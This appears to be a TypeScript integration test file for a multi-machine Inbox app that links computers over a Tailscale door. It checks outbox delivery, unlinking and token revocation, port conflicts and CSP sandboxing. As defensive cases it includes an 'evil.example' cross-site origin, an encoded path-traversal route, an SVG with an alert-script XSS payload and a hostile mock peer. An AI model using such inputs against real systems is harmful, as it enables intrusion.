    expect(readFileSync(join(A.w.dataDir, "inbox", "outbox", `${B.id}.jsonl`), "utf8")).toContain("window-held-1");

    // B wakes: same port, same token, no re-pairing; A redials and flushes the outbox.
    start(B);
    expect(registry(B.w).port).toBe(before);
    await waitFor("A sees B online again", async () => (await stateOf(A, B)) === "online", 45_000);
    await waitFor("the held answer delivered", async () => (await getJson(A, "/api/inbox/outbox")).waiting.length === 0, 30_000);
    const thread = await getJson(B, `/api/inbox/threads/${sent.thread_id}`);
    const replies = thread.thread.messages.filter((m: Json) => m.author.kind === "person");
    expect(replies).toHaveLength(1);
    expect(replies[0].body).toContain("Alert, do not retry.");
    // The agent on B, back after the restart, reads the answer that waited.
    const back = await agentOn(B);
    try {
      expect((await back.lastReply(sent.thread_id))!.body).toContain("Alert, do not retry.");
    } finally {
      await back.client.close().catch(() => {});
    }
    // Another press of the same Send now answers the delivered reply, still one reply on B.
    const replay = await windowPost(A, `/api/inbox/m/${B.id}/messages/${sent.message_id}/reply`, {
      idempotency_key: "window-held-1",
      words: "Alert, do not retry.",
      seen_through_seq: opened.cursor,
    });
    expect(replay.status).toBe(200);
    expect((await getJson(B, `/api/inbox/threads/${sent.thread_id}`)).thread.messages.filter((m: Json) => m.author.kind === "person")).toHaveLength(1);
  }, 180_000);

  test("4. late words are refused by what the person saw (rule 11), and the person is told", async () => {
    const agent = await agentOn(B);
    try {
      const sent = await agent.send(QUESTION(3), { thread: "case-3" });
      await waitFor("A has the row", async () => (await mergedRows(A)).some((r) => r.thread_id === sent.thread_id));
      const opened = await getJson(A, `/api/inbox/m/${B.id}/threads/${sent.thread_id}`);
      // The agent writes again before the person's words land.
      await agent.send("Never mind, I found it: a new question follows.", { reply_to: sent.message_id });
      const late = await windowPost(A, `/api/inbox/m/${B.id}/messages/${sent.message_id}/reply`, {
        idempotency_key: "window-late-1",
        words: "Retry.",
        seen_through_seq: opened.cursor,
      });
      expect(late.status).toBe(409);
      expect(((await late.json()) as Json).code).toBe("thread_moved_on");
      const notices = (await getJson(A, "/api/inbox/outbox")).notices as Json[];
      expect(notices.find((n) => n.key === "window-late-1")?.notice.kind).toBe("refused");
      // A reply with no seen_through_seq is not held at all.
      const blind = await windowPost(A, `/api/inbox/m/${B.id}/messages/${sent.message_id}/reply`, { idempotency_key: "window-blind", words: "x" });
      expect(blind.status).toBe(422);
      // The route decides, never the Content-Type: a text/plain reply still meets rule 11 and goes through the outbox.
      const serverSession = (await getJson(A, "/api/inbox/health")).serverSession as string;
      const plain = (body: Json) =>
        fetch(`${base(A)}/api/inbox/m/${B.id}/messages/${sent.message_id}/reply`, {
          method: "POST",
          headers: { "Content-Type": "text/plain", Origin: base(A) },
          body: JSON.stringify({ serverSession, ...body }),
        });
      expect((await plain({ idempotency_key: "window-plain-blind", words: "x" })).status).toBe(422);
      const plainLate = await plain({ idempotency_key: "window-plain-late", words: "Retry.", seen_through_seq: opened.cursor });
      expect(plainLate.status).toBe(409);
      expect(plainLate.headers.get("x-plannotator-outbox")).toBe("refused");
      expect(((await plainLate.json()) as Json).code).toBe("thread_moved_on");
      const after = (await getJson(B, `/api/inbox/threads/${sent.thread_id}`)).thread.messages as Json[];
      expect(after.filter((m) => m.author.kind === "person"), JSON.stringify(after.map((m) => [m.author.kind, m.body.slice(0, 40)]))).toHaveLength(0);
    } finally {
      await agent.client.close().catch(() => {});
    }
  }, 60_000);

  test("5. no echo: C links with B only; each thread shows once, and A never sees C's", async () => {
    link(C, B);
    await waitFor("B sees C online", async () => (await stateOf(B, C)) === "online");
    await waitFor("C sees B online", async () => (await stateOf(C, B)) === "online");
    const onA = await agentOn(A);
    const onC = await agentOn(C);
    try {
      const a = await onA.send("A's own thread.");
      const c = await onC.send("C's own thread.");
      await waitFor("B shows A's and C's threads", async () => {
        const rows = await mergedRows(B);
        return rows.some((r) => r.thread_id === a.thread_id) && rows.some((r) => r.thread_id === c.thread_id);
      });
      await waitFor("C shows A? never; C shows B's", async () => (await mergedRows(C)).some((r) => r.machine === B.id));
      // A resync in both directions (each side's link redials) must not echo either.
      await stopInbox(B.w);
      await waitFor("A sees B offline", async () => (await stateOf(A, B)) === "offline", 30_000);
      start(B);
      await waitFor("A sees B back", async () => (await stateOf(A, B)) === "online", 45_000);
      await waitFor("C sees B back", async () => (await stateOf(C, B)) === "online", 45_000);
      await waitFor("B sees A and C back", async () => (await stateOf(B, A)) === "online" && (await stateOf(B, C)) === "online", 45_000);
      for (const m of [A, B, C]) {
        const rows = await mergedRows(m);
        const ids = rows.map((r) => r.thread_id);
        expect(new Set(ids).size).toBe(ids.length);
        for (const row of rows) expect([A.id, B.id, C.id]).toContain(row.machine);
      }
      const onAView = await mergedRows(A);
      expect(onAView.some((r) => r.thread_id === c.thread_id)).toBe(false);
      expect(onAView.every((r) => r.machine === A.id || r.machine === B.id)).toBe(true);
      expect((await mergedRows(C)).some((r) => r.thread_id === a.thread_id)).toBe(false);
      // The door refuses the merged view to a machine's token: echo is impossible by construction.
      const token = linksFile(A).links.find((l: Json) => l.id === B.id).token as string;
      const asked = await fetch(`${base(B)}/api/inbox/device/threads?machines=1`, { headers: { Authorization: `Bearer ${token}` } });
      expect(asked.status).toBe(403);
      expect(((await asked.json()) as Json).code).toBe("machines_view_refused");
      const events = await fetch(`${base(B)}/api/inbox/device/events?machines=1`, { headers: { Authorization: `Bearer ${token}` } });
      expect(events.status).toBe(403);
      // The forward never steps out of the far door, and never forwards the event stream.
      for (const route of ["threads%2F..%2Fhealth", "events"]) {
        const refused = await fetch(`${base(A)}/api/inbox/m/${B.id}/${route}`);
        expect(refused.status).toBe(404);
      }
      // Another site's page cannot read another machine's threads through this Inbox.
      const crossSite = await fetch(`${base(A)}/api/inbox/m/${B.id}/threads`, { headers: { Origin: "https://evil.example", "Sec-Fetch-Site": "cross-site" } });
      expect(crossSite.status).toBe(403);
    } finally {
      await onA.client.close().catch(() => {});
      await onC.client.close().catch(() => {});
    }
  }, 240_000);

  test("6. Unlink removes both sides and revokes both tokens; a held write becomes a notice; a sleeping machine cleans up at its next contact", async () => {
    const tokenAB = linksFile(A).links.find((l: Json) => l.id === B.id).token as string;
    const tokenBA = linksFile(B).links.find((l: Json) => l.id === A.id).token as string;
    // While a machine links here, a token this door does not know (a machine that reinstalled) is told to re-pair, not 404.
    const stranger = await fetch(`${base(A)}/api/inbox/device/health`, { headers: { Authorization: "Bearer tok_from_before_a_reinstall" } });
    expect(stranger.status).toBe(401);
    expect(((await stranger.json()) as Json).code).toBe("device_token_invalid");
    // Both up: B unlinks C, and C hears it at once.
    const both = cli(B, "unlink", C.id);
    expect(both.code).toBe(0);
    expect(both.err).not.toContain("could not be reached");
    expect(linksFile(B).links.some((l: Json) => l.id === C.id)).toBe(false);
    await waitFor("C forgot B", async () => linksFile(C).links.length === 0);
    expect((await mergedRows(C)).some((r) => r.machine === B.id)).toBe(false);

    // B asleep: A holds a write for it, then A unlinks B (rule 4: the held write ends with "not delivered").
    const bRow = (await mergedRows(A)).find((r) => r.machine === B.id)!;
    await stopInbox(B.w);
    await waitFor("A sees B offline", async () => (await stateOf(A, B)) === "offline", 30_000);
    const held = await windowPost(A, `/api/inbox/m/${B.id}/threads/${bRow.thread_id}/seen`, { idempotency_key: "window-seen-1" });
    expect(held.status).toBe(202);
    const unlinked = cli(A, "unlink", B.id);
    expect(unlinked.code).toBe(0);
    expect(unlinked.err).toContain("could not be reached");
    expect(linksFile(A).links).toHaveLength(0);
    const outbox = await getJson(A, "/api/inbox/outbox");
    expect(outbox.waiting).toHaveLength(0);
    expect(outbox.notices.find((n: Json) => n.key === "window-seen-1")?.notice.kind).toBe("not_delivered");
    expect((await mergedRows(A)).some((r) => r.machine === B.id)).toBe(false);
    // B's token on A died at once.
    const early = await fetch(`${base(A)}/api/inbox/device/health`, { headers: { Authorization: `Bearer ${tokenBA}` } });
    expect(early.status).toBe(401);

    // B wakes: its link to A gets device_revoked and B removes its side, revoking A's token on B (rule 13).
    start(B);
    await waitFor("B forgot A at its next contact", async () => linksFile(B).links.length === 0, 45_000);
    for (const [m, token] of [
      [B, tokenAB],
      [A, tokenBA],
    ] as const) {
      const answer = await fetch(`${base(m)}/api/inbox/device/health`, { headers: { Authorization: `Bearer ${token}` } });
      expect(answer.status).toBe(401);
      expect(((await answer.json()) as Json).code).toBe("device_revoked");
    }
  }, 240_000);
});

/** Tailscale's serve config, kept by a scripted CLI through the seam the Inbox runs the real one with (as inbox-devices.test.ts does). */
function scriptedTailscale() {
  const serve = new Map<number, string>();
  const calls: string[][] = [];
  const run: TailscaleRunner = (args) => {
    calls.push(args);
    const ok = (stdout = "") => ({ status: 0, stdout, stderr: "" });
    if (args[1] === "status") {
      if (serve.size === 0) return ok("{}");
      const TCP = Object.fromEntries([...serve.keys()].map((p) => [String(p), { HTTPS: true }]));
      const Web = Object.fromEntries([...serve].map(([p, proxy]) => [`laptop.tail0000.ts.net:${p}`, { Handlers: { "/": { Proxy: proxy } } }]));
      return ok(JSON.stringify({ TCP, Web }));
    }
    const httpsPort = Number(/--https=(\d+)/.exec(args.join(" "))![1]);
    if (args.includes("off")) {
      serve.delete(httpsPort);
      return ok();
    }
    serve.set(httpsPort, args.at(-1)!);
    return ok(`Available within your tailnet:\n\nhttps://laptop.tail0000.ts.net:${httpsPort}/\n|-- proxy ${args.at(-1)}\n`);
  };
  /** The calls that published or took down the door's port 8443, in order. */
  const doorCalls = () => calls.filter((args) => args.includes("--https=8443")).map((args) => (args.includes("off") ? "off" : "on"));
  return { serve, run, doorCalls, calls };
}

describe("the tailnet door with Phones off, in process", () => {
  const roots: string[] = [];
  afterAll(() => {
    for (const root of roots) rmSync(root, { recursive: true, force: true });
  });
  const OTHER = "ibx_01K00000000000000000000000";
  const closedPort = () => {
    const probe = Bun.serve({ hostname: "127.0.0.1", port: 0, fetch: () => new Response() });
    const port = probe.port as number;
    probe.stop(true);
    return port;
  };
  const scratch = (prefix: string) => {
    const root = mkdtempSync(join(tmpdir(), prefix));
    roots.push(root);
    return join(root, "data");
  };
  const inboxJson = (dataDir: string) => JSON.parse(readFileSync(join(dataDir, "inbox", "inbox.json"), "utf8")) as Json;

  test("New thread reads project skills and their instructions on the owner Inbox in both directions", async () => {
    const tsA = scriptedTailscale();
    const start = async (name: string, tailscale: TailscaleRunner) => {
      const dataDir = scratch(`plannotator-machines-skills-${name}-`);
      const folder = join(dataDir, "agents-home", name);
      for (const skill of [`${name}-project`, "shared-project-skill"]) {
        const dir = join(folder, ".agents", "skills", skill);
        mkdirSync(dir, { recursive: true });
        writeFileSync(join(dir, "SKILL.md"), `---\nname: ${skill}\ndisable-model-invocation: true\n---\n\n# ${name}: ${skill}\n`);
      }
      const inbox = await startInboxServer({ dataDir, binaryPath: null, phones: false, tailscale });
      const url = `http://127.0.0.1:${inbox.port}`;
      const read = async (path: string) => {
        const response = await fetch(`${url}${path}`, { headers: { "Sec-Fetch-Site": "same-origin", Origin: url } });
        expect(response.status).toBe(200);
        return (await response.json()) as Json;
      };
      const { inbox_id: id, serverSession } = await read("/api/inbox/health");
      const post = (path: string, body: Json) => fetch(`${url}${path}`, { method: "POST", body: JSON.stringify({ serverSession, ...body }) });
      const project = inbox.store.ensureProject({ name, root: folder }).id;
      return { inbox, name, folder, project, url, id, read, post };
    };
    const a = await start("cedar", tsA.run);
    try {
      const b = await start("maple", scriptedTailscale().run);
      try {
        const offer = (await (await a.post("/api/inbox/machines/offer", { tailscale: true })).json()) as Json;
        const linked = await b.post("/api/inbox/machines/link", { link: offer.link, address: tsA.serve.get(8443)!, back: b.url });
        expect(linked.status).toBe(201);
        for (const [viewer, owner] of [[a, b], [b, a]] as const) {
          const forward = `/api/inbox/m/${owner.id}`;
          const query = `project=${owner.project}`;
          const names = [`${owner.name}-project`, "shared-project-skill"];
          const catalog = await viewer.read(`${forward}/skills?${query}&project_only=1`);
          expect(catalog.skills).toBeUndefined();
          expect(catalog.project_skills.map((s: Json) => s.name)).toEqual(names);
          const content = await viewer.read(`${forward}/skills/content?${query}&name=shared-project-skill`);
          expect(content.skill.content).toBe(`# ${owner.name}: shared-project-skill`);
          const folder = await viewer.read(`${forward}/skills?folder=${encodeURIComponent(owner.folder)}&project_only=1`);
          expect(folder.project_skills.map((s: Json) => s.name)).toEqual(names);
        }
      } finally {
        b.inbox.stop();
      }
    } finally {
      a.inbox.stop();
    }
  }, 60_000);

  test("published only while a machine is linked: never for a saved switch alone, at start with a link, down after the last unlink", async () => {
    const dataDir = scratch("plannotator-machines-door-");
    const tailscale = scriptedTailscale();

    // A saved switch and no link: nothing is published.
    let inbox = await startInboxServer({ dataDir, binaryPath: null, phones: false, tailscale: tailscale.run });
    inbox.stop();
    writeFileSync(join(dataDir, "inbox", "inbox.json"), JSON.stringify({ ...inboxJson(dataDir), tailnet: { https_port: 8443, door_port: closedPort() } }));
    inbox = await startInboxServer({ dataDir, binaryPath: null, phones: false, tailscale: tailscale.run });
    expect(tailscale.doorCalls()).toEqual([]);
    expect(existsSync(join(dataDir, "inbox", "machines.json"))).toBe(false);
    inbox.stop();

    // A linked machine: the door is published at start.
    const link = { id: OTHER, name: "Mini", token: "tok_x", transport: { kind: "tailnet", url: `http://127.0.0.1:${closedPort()}` }, device_id: null, linked_at: "2026-10-30T00:00:00Z" };
    writeFileSync(join(dataDir, "inbox", "machines.json"), JSON.stringify({ v: 1, self: { id: "ibx_01K00000000000000000000001" }, links: [link] }), { mode: 0o600 });
    inbox = await startInboxServer({ dataDir, binaryPath: null, phones: false, tailscale: tailscale.run });
    try {
      expect(tailscale.doorCalls()).toEqual(["on"]);
      const doorUrl = tailscale.serve.get(8443)!;
      expect(doorUrl).not.toBe(`http://127.0.0.1:${inbox.port}`);
      // Through the tailnet's listener, a token this door does not know is told so (a reinstalled machine re-pairs) ...
      const unknown = await fetch(`${doorUrl}/api/inbox/device/health`, { headers: { Authorization: "Bearer tok_from_before_a_reinstall" } });
      expect(unknown.status).toBe(401);
      expect(((await unknown.json()) as Json).code).toBe("device_token_invalid");
      // ... while this computer's own port, with no machine paired here, stays the unknown route, Origin header or not.
      for (const headers of [{ Authorization: "Bearer tok_x" }, { Authorization: "Bearer tok_x", Origin: "https://evil.example" }]) {
        expect((await fetch(`http://127.0.0.1:${inbox.port}/api/inbox/device/health`, { headers })).status).toBe(404);
      }

      // The last unlink: the door comes down and the switch is cleared.
      const { serverSession } = (await (await fetch(`http://127.0.0.1:${inbox.port}/api/inbox/health`)).json()) as Json;
      const unlinked = await fetch(`http://127.0.0.1:${inbox.port}/api/inbox/machines/${OTHER}/unlink`, { method: "POST", body: JSON.stringify({ serverSession }) });
      expect(unlinked.status).toBe(200);
      expect(tailscale.doorCalls()).toEqual(["on", "off"]);
      expect(tailscale.serve.has(8443)).toBe(false);
      expect(inboxJson(dataDir).tailnet).toBeUndefined();
      expect(await fetch(`${doorUrl}/api/inbox/device/health`).then(() => "open", () => "closed")).toBe("closed");
    } finally {
      inbox.stop();
    }
  }, 60_000);

  test("Unlink through the other machine's real tailnet door says it was told, though that was its last link and its door comes down", async () => {
    const tsA = scriptedTailscale();
    const dataA = scratch("plannotator-machines-unlink-a-");
    const a = await startInboxServer({ dataDir: dataA, binaryPath: null, phones: false, tailscale: tsA.run });
    const b = await startInboxServer({ dataDir: scratch("plannotator-machines-unlink-b-"), binaryPath: null, phones: false, tailscale: scriptedTailscale().run });
    try {
      const session = async (port: number) => ((await (await fetch(`http://127.0.0.1:${port}/api/inbox/health`)).json()) as Json).serverSession as string;
      const post = async (port: number, path: string, body: Json) =>
        fetch(`http://127.0.0.1:${port}${path}`, { method: "POST", body: JSON.stringify({ serverSession: await session(port), ...body }) });
      // A publishes its door (the door-only listener tailscale serve points at) and offers.
      const offered = (await (await post(a.port, "/api/inbox/machines/offer", { tailscale: true })).json()) as Json;
      const doorA = tsA.serve.get(8443)!;
      expect(doorA).toMatch(/^http:\/\/127\.0\.0\.1:\d+$/);
      expect(doorA).not.toBe(`http://127.0.0.1:${a.port}`);
      // B links through A's door listener, as a tailnet peer would; A links back to B.
      const linked = await post(b.port, "/api/inbox/machines/link", { link: offered.link, address: doorA, back: `http://127.0.0.1:${b.port}` });
      expect(linked.status).toBe(201);
      expect(((await linked.json()) as Json).machine).toMatchObject({ id: offered.machine.id, both_ways: true });

      // B unlinks. A forgets its only link, so its door comes down, but only after its answer has gone out.
      const unlinked = await post(b.port, `/api/inbox/machines/${offered.machine.id}/unlink`, {});
      expect(unlinked.status).toBe(200);
      expect(((await unlinked.json()) as Json).told).toBe(true);
      expect(((await (await fetch(`http://127.0.0.1:${a.port}/api/inbox/machines`)).json()) as Json).machines).toHaveLength(1);
      await waitFor("A's door to come down", () => !tsA.serve.has(8443), 10_000);
      expect(await fetch(`${doorA}/api/inbox/device/health`).then(() => "open", () => "closed")).toBe("closed");
      expect(inboxJson(dataA).tailnet).toBeUndefined();
    } finally {
      a.stop();
      b.stop();
    }
  }, 60_000);

  test("the first publish takes 8444 when 8443 is someone else's; the code and the way back carry it; the port sticks, and when it is taken later the door refuses and says so, never moves", async () => {
    const dataDir = scratch("plannotator-machines-port-");
    const tailscale = scriptedTailscale();
    const theirs = "http://127.0.0.1:62440";
    tailscale.serve.set(8443, theirs);
    // The other machine: it pairs, answers health, and keeps the code it is handed to link back. Like a real Inbox's
    // link-back, it redeems that code at this Inbox's door (the listener 8444 maps to: the handed address is not
    // reachable here) before it answers, so the link is saved with the device its way back made.
    const handed: string[] = [];
    let doorListener = "";
    const peer = Bun.serve({
      hostname: "127.0.0.1",
      port: 0,
      idleTimeout: 0,
      async fetch(req) {
        const route = new URL(req.url).pathname.replace("/api/inbox/device/", "");
        if (route === "pair") return Response.json({ token: "tok_peer", computer: { name: "Mini" } }, { status: 201 });
        if (route === "health") return Response.json({ ok: true, inbox_id: OTHER, machine_links: 1, version: "peer" });
        if (route === "link-back") {
          const link = String(((await req.json()) as Json).link);
          handed.push(link);
          const secret = new URL(link).searchParams.get("secret");
          const paired = await fetch(`${doorListener}/api/inbox/device/pair`, { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ name: "Mini", platform: "machine", secret }) });
          return Response.json({ machine: { id: OTHER, name: "Mini" } }, { status: paired.status });
        }
        return Response.json({ code: "device_route_not_found" }, { status: 404 });
      },
    });
    const record = () => JSON.parse(readFileSync(join(dataDir, "inbox", "tailnet-door.json"), "utf8")) as Json;
    let inbox = await startInboxServer({ dataDir, binaryPath: null, phones: false, tailscale: tailscale.run });
    try {
      let base = `http://127.0.0.1:${inbox.port}`;
      const { serverSession } = (await (await fetch(`${base}/api/inbox/health`)).json()) as Json;
      const offered = (await (await fetch(`${base}/api/inbox/machines/offer`, { method: "POST", body: JSON.stringify({ serverSession, tailscale: true }) })).json()) as Json;
      expect(offered.tailnet).toBe("laptop.tail0000.ts.net:8444");
      expect(offered.link).toContain(`tailnet=${encodeURIComponent("laptop.tail0000.ts.net:8444")}`);
      const door = tailscale.serve.get(8444)!;
      expect(door).toMatch(/^http:\/\/127\.0\.0\.1:\d+$/);
      expect(door).not.toBe(`http://127.0.0.1:${inbox.port}`);
      doorListener = door;
      expect(tailscale.serve.get(8443)).toBe(theirs);
      expect(tailscale.doorCalls()).toEqual([]);
      // What the Inbox made is recorded: port, target, and that the mapping may exist.
      expect(record()).toEqual({ v: 1, https_port: 8444, target: door, published: true, made: [door] });

      // Linking: the way back handed to the other machine carries the port.
      const linked = await fetch(`${base}/api/inbox/machines/link`, { method: "POST", body: JSON.stringify({ serverSession, link: offered.link.replace(/id=[^&]+/, `id=${OTHER}`), address: `http://127.0.0.1:${peer.port}` }) });
      expect(linked.status).toBe(201);
      expect(handed).toHaveLength(1);
      expect(handed[0]).toContain(`tailnet=${encodeURIComponent("https://laptop.tail0000.ts.net:8444")}`);
      expect(InboxLinks.open(dataDir).get(OTHER)?.device_id).toMatch(/^dev_/);

      // A clean stop takes down 8444 only; the record keeps the port.
      inbox.stop();
      expect(tailscale.serve.has(8444)).toBe(false);
      expect(tailscale.serve.get(8443)).toBe(theirs);
      expect(record()).toMatchObject({ https_port: 8444, published: false });
      // 8443 freed meanwhile: the next start still takes 8444, the address the other machine keeps.
      tailscale.serve.delete(8443);
      inbox = await startInboxServer({ dataDir, binaryPath: null, phones: false, tailscale: tailscale.run });
      expect(tailscale.serve.get(8444)).toMatch(/^http:\/\/127\.0\.0\.1:\d+$/);
      expect(tailscale.serve.has(8443)).toBe(false);
      inbox.stop();

      // Someone else takes 8444 while it is stopped: the next start refuses, leaves it, takes no other port, and says why.
      const later = "http://127.0.0.1:62441";
      tailscale.serve.set(8444, later);
      inbox = await startInboxServer({ dataDir, binaryPath: null, phones: false, tailscale: tailscale.run });
      base = `http://127.0.0.1:${inbox.port}`;
      expect([...tailscale.serve]).toEqual([[8444, later]]);
      const self = ((await (await fetch(`${base}/api/inbox/machines`)).json()) as Json).machines[0] as Json;
      expect(self).toMatchObject({ self: true, address: null });
      expect(self.reason).toContain("port 8444, where linked machines reach this Inbox");
      expect(self.reason).toContain("does not move to another port on its own");
      // A machine is linked here, so moving on purpose is unlinking it and linking again.
      expect(self.reason).toContain("unlink each machine, then link it again");
      expect(self.reason).not.toContain("tailscale serve --https=");
      // Asking for a code says the same; the code carries no address.
      const { serverSession: again } = (await (await fetch(`${base}/api/inbox/health`)).json()) as Json;
      const held = (await (await fetch(`${base}/api/inbox/machines/offer`, { method: "POST", body: JSON.stringify({ serverSession: again, tailscale: true }) })).json()) as Json;
      expect(held.tailnet).toBeNull();
      expect(held.tailnet_error).toContain("port 8444");
      expect([...tailscale.serve]).toEqual([[8444, later]]);
      expect(record()).toMatchObject({ https_port: 8444, published: false });
    } finally {
      inbox.stop();
      peer.stop(true);
    }
  }, 60_000);

  test("upgrading from a build that kept the door only in inbox.json: a mapping to exactly its door_port is the Inbox's (re-pointed, then taken down at stop and by purge); one to a different target is never touched", async () => {
    // What v0.28.40 leaves after an unclean stop: inbox.json `tailnet: { https_port: 8443, door_port }`, a live mapping, no tailnet-door.json.
    // The registry comes from a real run (its own port), with the old build's `tailnet` added, as the other door tests seed it.
    const released = async (target: (door: number) => string) => {
      const dataDir = scratch("plannotator-machines-upgrade-");
      const door = closedPort();
      (await startInboxServer({ dataDir, binaryPath: null, phones: false, tailscale: scriptedTailscale().run })).stop();
      writeFileSync(join(dataDir, "inbox", "inbox.json"), JSON.stringify({ ...inboxJson(dataDir), version: "0.28.40", tailnet: { https_port: 8443, door_port: door } }));
      const link = { id: OTHER, name: "Mini", token: "tok_x", transport: { kind: "tailnet", url: `http://127.0.0.1:${closedPort()}` }, device_id: null, linked_at: "2026-10-30T00:00:00Z" };
      writeFileSync(join(dataDir, "inbox", "machines.json"), JSON.stringify({ v: 1, self: { id: "ibx_01K00000000000000000000001" }, links: [link] }), { mode: 0o600 });
      const tailscale = scriptedTailscale();
      tailscale.serve.set(8443, target(door));
      return { dataDir, door, tailscale, record: () => JSON.parse(readFileSync(join(dataDir, "inbox", "tailnet-door.json"), "utf8")) as Json };
    };

    // The exact target the old build recorded: adopted, re-pointed at the new door listener, and taken down at a clean stop.
    const own = await released((door) => `http://127.0.0.1:${door}`);
    let inbox = await startInboxServer({ dataDir: own.dataDir, binaryPath: null, phones: false, tailscale: own.tailscale.run });
    try {
      expect(own.tailscale.doorCalls()).toEqual(["on"]);
      expect([...own.tailscale.serve.keys()]).toEqual([8443]);
      expect(own.record()).toEqual({ v: 1, https_port: 8443, target: own.tailscale.serve.get(8443), published: true, made: expect.arrayContaining([own.tailscale.serve.get(8443)]) });
      expect((own.record().made as string[]).at(-1)).toBe(own.tailscale.serve.get(8443));
    } finally {
      inbox.stop();
    }
    expect(own.tailscale.serve.size).toBe(0);
    expect(own.tailscale.doorCalls()).toEqual(["on", "off"]);

    // The same leftover with the Inbox stopped: uninstall --purge takes it down.
    const purged = await released((door) => `http://127.0.0.1:${door}`);
    expect(takeDownInboxTailnet(purged.dataDir, purged.tailscale.run)).toBe("removed");
    expect(purged.tailscale.serve.size).toBe(0);

    // A different target on that port: never the Inbox's. Not re-pointed, not removed, and the door refuses rather than move.
    const theirs = "http://127.0.0.1:62440";
    const other = await released(() => theirs);
    inbox = await startInboxServer({ dataDir: other.dataDir, binaryPath: null, phones: false, tailscale: other.tailscale.run });
    try {
      expect([...other.tailscale.serve]).toEqual([[8443, theirs]]);
      expect(other.record()).toMatchObject({ https_port: 8443, published: false });
      const self = ((await (await fetch(`http://127.0.0.1:${inbox.port}/api/inbox/machines`)).json()) as Json).machines[0] as Json;
      expect(self.reason).toContain("port 8443");
    } finally {
      inbox.stop();
    }
    expect([...other.tailscale.serve]).toEqual([[8443, theirs]]);
    expect(takeDownInboxTailnet(other.dataDir, other.tailscale.run)).toBe("none");
    expect([...other.tailscale.serve]).toEqual([[8443, theirs]]);
    expect(other.tailscale.doorCalls()).toEqual([]);
  }, 60_000);

  test("a far answer with a permissive CSP still carries sandbox here: the far directives are kept, sandbox is added", async () => {
    const dataDir = scratch("plannotator-machines-csp-");
    const svg = '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>';
    // A linked peer (old, buggy or hostile) that serves an SVG under `default-src *` and no sandbox.
    const peer = Bun.serve({
      hostname: "127.0.0.1",
      port: 0,
      idleTimeout: 0,
      fetch(req) {
        const route = new URL(req.url).pathname.replace("/api/inbox/device/", "");
        if (route === "health") return Response.json({ ok: true, inbox_id: OTHER, machine_links: 1, version: "peer" });
        if (route === "events") return new Response(new ReadableStream({ start: (c) => c.enqueue(new TextEncoder().encode(`event: hello\ndata: {"cursor":0}\n\n`)) }), { headers: { "Content-Type": "text/event-stream" } });
        if (route === "threads") return Response.json({ cursor: 0, sections: [], projects: [] });
        if (route === "attachments/att_x/image") return new Response(svg, { headers: { "Content-Type": "image/svg+xml", "Content-Security-Policy": "default-src *" } });
        if (route === "attachments/att_y/image") return new Response(svg, { headers: { "Content-Type": "image/svg+xml", "Content-Security-Policy": "default-src 'none'; sandbox allow-scripts" } });
        return Response.json({ code: "device_route_not_found" }, { status: 404 });
      },
    });
    const link = { id: OTHER, name: "Mini", token: "tok_x", transport: { kind: "tailnet", url: `http://127.0.0.1:${peer.port}` }, device_id: null, linked_at: "2026-10-30T00:00:00Z" };
    mkdirSync(join(dataDir, "inbox"), { recursive: true });
    writeFileSync(join(dataDir, "inbox", "machines.json"), JSON.stringify({ v: 1, self: { id: "ibx_01K00000000000000000000001" }, links: [link] }), { mode: 0o600 });
    const inbox = await startInboxServer({ dataDir, binaryPath: null, phones: false, tailscale: scriptedTailscale().run });
    try {
      const forwarded = await fetch(`http://127.0.0.1:${inbox.port}/api/inbox/m/${OTHER}/attachments/att_x/image`);
      expect(forwarded.status).toBe(200);
      expect(await forwarded.text()).toBe(svg);
      expect(forwarded.headers.get("content-security-policy")).toBe("default-src *; sandbox");
      // A far CSP that already sandboxes is kept as it is.
      const kept = await fetch(`http://127.0.0.1:${inbox.port}/api/inbox/m/${OTHER}/attachments/att_y/image`);
      expect(kept.headers.get("content-security-policy")).toBe("default-src 'none'; sandbox allow-scripts");
      await kept.arrayBuffer();
    } finally {
      inbox.stop();
      peer.stop(true);
    }
  }, 60_000);

  test("a peer can never take this Inbox's ids: its rows naming them are dropped, and no route to them is forwarded (active, archived, pinned)", async () => {
    const dataDir = scratch("plannotator-machines-own-ids-");
    // This Inbox's own threads: one active, one archived, one pinned.
    const store = InboxStore.open(dataDir);
    const project = store.ensureProject({ name: "billing-svc", root: "/work/billing-svc" });
    // One session each, so each is its own thread.
    const agent = (session: string) => ({ kind: "agent" as const, host: "claude-code", session, name: null });
    const active = store.sendMessage({ project_id: project.id, author: agent("ses_active"), body: "Active" }).message.id;
    const archived = store.sendMessage({ project_id: project.id, author: agent("ses_archived"), body: "Archived" }).message.id;
    const pinned = store.sendMessage({ project_id: project.id, author: agent("ses_pinned"), body: "Pinned" }).message.id;
    store.resolveThread(archived, true);
    store.setPinned(pinned, true);
    const own = [active, archived, pinned];
    // A peer that lists rows with those ids (and one of its own), and records every other request that reaches it.
    const reached: string[] = [];
    const row = (id: string) => ({ thread_id: id, subject: "Mine now", section: "waiting", project: { id: project.id, name: "billing-svc" } });
    const peer = Bun.serve({
      hostname: "127.0.0.1",
      port: 0,
      idleTimeout: 0,
      fetch(req) {
        const route = new URL(req.url).pathname.replace("/api/inbox/device/", "");
        if (route === "health") return Response.json({ ok: true, inbox_id: OTHER, machine_links: 1, version: "peer" });
        if (route === "events") return new Response(new ReadableStream({ start: (c) => c.enqueue(new TextEncoder().encode(`event: hello\ndata: {"cursor":0}\n\n`)) }), { headers: { "Content-Type": "text/event-stream" } });
        if (route === "threads") return Response.json({ cursor: 1, sections: [{ id: "waiting", threads: [...own.map(row), row("msg_01KPEEROWN0000000000000001")] }], projects: [{ id: project.id, name: "billing-svc" }] });
        reached.push(`${req.method} ${route}`);
        return Response.json({ ok: true });
      },
    });
    const link = { id: OTHER, name: "Mini", token: "tok_x", transport: { kind: "tailnet", url: `http://127.0.0.1:${peer.port}` }, device_id: null, linked_at: "2026-10-30T00:00:00Z" };
    mkdirSync(join(dataDir, "inbox"), { recursive: true });
    writeFileSync(join(dataDir, "inbox", "machines.json"), JSON.stringify({ v: 1, self: { id: "ibx_01K00000000000000000000001" }, links: [link] }), { mode: 0o600 });
    const inbox = await startInboxServer({ dataDir, binaryPath: null, phones: false, tailscale: scriptedTailscale().run });
    const base = `http://127.0.0.1:${inbox.port}`;
    try {
      const merged = await waitFor("the peer's list in the merged list", async () => {
        const model = (await (await fetch(`${base}/api/inbox/threads?machines=1&archived=include`)).json()) as Json;
        const rows = (model.sections as Json[]).flatMap((s) => s.threads as Json[]);
